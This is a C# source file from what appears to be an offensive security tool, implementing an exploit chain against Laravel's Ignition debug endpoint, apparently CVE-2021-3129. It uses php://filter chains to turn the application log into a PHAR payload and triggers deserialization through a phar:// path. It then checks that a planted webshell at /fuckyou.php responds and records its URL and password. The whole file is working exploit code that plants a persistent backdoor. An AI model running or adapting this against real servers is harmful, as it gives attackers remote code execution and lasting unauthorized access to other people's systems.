using System.Text.Json;
using System.Text.RegularExpressions;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class FrameworkCatalog
{
    private static readonly IReadOnlyDictionary<string, string> LaravelHeaders = PocRules.Headers("Content-Type", "application/json");

    private static async Task<PocOutcome> Laravel3129VerifyAsync(PocExecution execution)
    {
        const string endpoint = "/_ignition/execute-solution";
        NativeHttpResponse? last = null;
        for (var index = 0; index < 5; index++)
            last = await LaravelSolutionAsync(execution, endpoint, "php://filter/write=convert.iconv.utf-8.utf-16be|convert.quoted-printable-encode|convert.iconv.utf-16be.utf-8|convert.base64-decode/resource=../storage/logs/laravel.log").ConfigureAwait(false);
        var aa = await LaravelSolutionAsync(execution, endpoint, "AA").ConfigureAwait(false);
        if (aa.StatusCode != 500) return PocOutcome.No("Ignition AA 探测未返回 500", aa);
        var root = await LaravelPathAsync(execution, endpoint).ConfigureAwait(false);
        if (root.Length == 0) return PocOutcome.No("无法从 Ignition 堆栈提取应用根路径", aa);
        var windows = root.Contains(':', StringComparison.Ordinal);
        var payload = windows ? Laravel3129Payloads.Windows : Laravel3129Payloads.Linux;
        var sent = await LaravelSolutionAsync(execution, endpoint, payload).ConfigureAwait(false);
        if (sent.StatusCode != 500) return PocOutcome.No("平台 PHAR payload 写入未返回预期 500", sent);
        var filtered = await LaravelSolutionAsync(execution, endpoint, "php://filter/write=convert.quoted-printable-decode|convert.iconv.utf-16le.utf-8|convert.base64-decode/resource=../storage/logs/laravel.log").ConfigureAwait(false);
        if (filtered.StatusCode != 200) return PocOutcome.No("日志过滤转换未返回 200", filtered);
        root = await LaravelPathAsync(execution, endpoint).ConfigureAwait(false);
        var pharPath = windows
            ? "phar://" + root + @"\storage\logs\laravel.log\test.txt"
            : "phar://" + root + "/storage/logs/laravel.log/test.txt";
        last = await LaravelSolutionAsync(execution, endpoint, pharPath).ConfigureAwait(false);
        if (last.StatusCode != 500) return PocOutcome.No("PHAR 反序列化触发未返回预期 500", last);
        var shell = await execution.GetAsync("/fuckyou.php").ConfigureAwait(false);
        var matched = shell.StatusCode == 200;
        var outcome = PocOutcome.From(matched, matched ? "Laravel 日志 PHAR 全流程完成且 webshell 可访问" : "反序列化后 webshell 未返回 200", shell);
        outcome.Data["os"] = windows ? "windows" : "linux";
        outcome.Data["webshell"] = shell.Uri.ToString();
        outcome.Data["password"] = "pass";
        outcome.Data["application_path"] = root;
        return outcome;
    }

    private static Task<NativeHttpResponse> LaravelSolutionAsync(PocExecution execution, string endpoint, string viewFile)
    {
        var body = JsonSerializer.Serialize(new
        {
            solution = @"Facade\Ignition\Solutions\MakeViewVariableOptionalSolution",
            parameters = new { variableName = "username", viewFile },
        });
        return execution.SendAsync("POST", endpoint, body, LaravelHeaders, "application/json");
    }

    private static async Task<string> LaravelPathAsync(PocExecution execution, string endpoint)
    {
        var response = await execution.GetAsync(endpoint).ConfigureAwait(false);
        var match = Regex.Match(response.Text, @"#\d*\s(.*)(?:/|\\)vendor", RegexOptions.CultureInvariant, TimeSpan.FromSeconds(2));
        return match.Success ? match.Groups[1].Value.TrimEnd() : "";
    }
}
